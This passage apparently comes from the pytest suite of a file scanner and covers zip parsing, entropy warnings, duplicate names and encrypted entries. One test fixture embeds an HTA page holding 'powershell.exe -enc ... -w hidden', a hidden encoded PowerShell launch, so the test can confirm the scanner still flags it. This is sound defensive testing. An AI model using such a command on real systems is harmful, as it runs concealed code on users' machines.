        assert [c.path.split("!")[-1] for c in rep.children] == ["a.bin"]
        assert ("Very high file entropy" in titles(rep)) == warned


def test_a_page_in_front_of_an_archive_is_still_checked(scanner, tmp_path):
    page = b"<html><script>x = 'powershell.exe -enc SQBFAFgA -w hidden'</script></html>\n"
    alone = about(scan(scanner, tmp_path, "a.hta", page))
    rep = scan(scanner, tmp_path, "b.hta", page + deflated({"a.txt": b"hello"}))
    assert {title for title, _ in alone} <= titles(rep).keys() and about(rep.children[0]) == alone != []
    assert [c.path.split("!")[-1] for c in rep.children] == ["in-front-of-the-archive", "a.txt"]


# ---------------------------------------------------------------- nothing changes for ordinary archives

@pytest.mark.parametrize("compression", [zipfile.ZIP_STORED, zipfile.ZIP_DEFLATED, zipfile.ZIP_BZIP2, zipfile.ZIP_LZMA])
def test_an_ordinary_archive_is_read_as_zipfile_reads_it(compression):
    files = {**FILES, "Größe.txt": "ü".encode(), "日本.txt": b"utf-8"}
    data = make_zip(files, compression)
    z, plain = zips.open(data), zipfile.ZipFile(io.BytesIO(data))
    assert (z.odd, z.damaged, z.cut, z.left_out) == ("", False, False, 0) and z.data is data
    assert z.namelist() == plain.namelist() == list(files) and zips.open(z) is z
    assert [z.content(i, 1 << 20) for i in z.infolist()] == [(plain.read(i), "") for i in plain.infolist()]
    assert z.content(z.getinfo("a.txt"), 5) == (b"the q", "")
    with pytest.raises(KeyError):
        z.getinfo("nothing")


def test_the_last_of_two_entries_with_one_name_counts():
    """As in zipfile. Both are scanned as members."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z, pytest.warns(UserWarning):
        z.writestr("a.txt", b"old")
        z.writestr("a.txt", b"new")
    z = zips.open(buf.getvalue())
    assert z.content(z.getinfo("a.txt"), 9) == (b"new", "")
    assert [m.data for m in iter_members(buf.getvalue(), "zip", Budget(Limits()))] == [b"old", b"new"]


def test_names_in_two_spellings_are_not_odd():
    """CryEngine game packs write "\\" for "/" in one place; some tools write UTF-8 names without saying so."""
    def respell(name: bytes, own: bytes) -> bytes:
        data = bytearray(make_zip({"PLACE": b"x"}))
        for part in (own, name):
            at = data.index(b"PLACE")
            data[at:at + 5] = part
        return bytes(data)
    assert zips.open(respell(b"a/b.c", b"a\\b.c")).odd == ""
    assert zips.open(respell(b"\x81b.cd", "üb.c".encode())).odd == ""
    assert "other names" in zips.open(respell(b"a/b.c", b"a/b.d")).odd


def test_strong_encryption_is_not_odd():
    """PKWARE's: entries that are marked so, and locked."""
    data = odd_zips.flag(odd_zips.STRONG)(encrypt_zip({"a.txt": b"x"}, "s3cret"))
    assert zips.open(data).odd == ""
    budget = Budget(Limits())
    budget.passwords = ("s3cret",)
    assert [(m.data, m.encrypted) for m in iter_members(data, "zip", budget)] == [(None, True)]
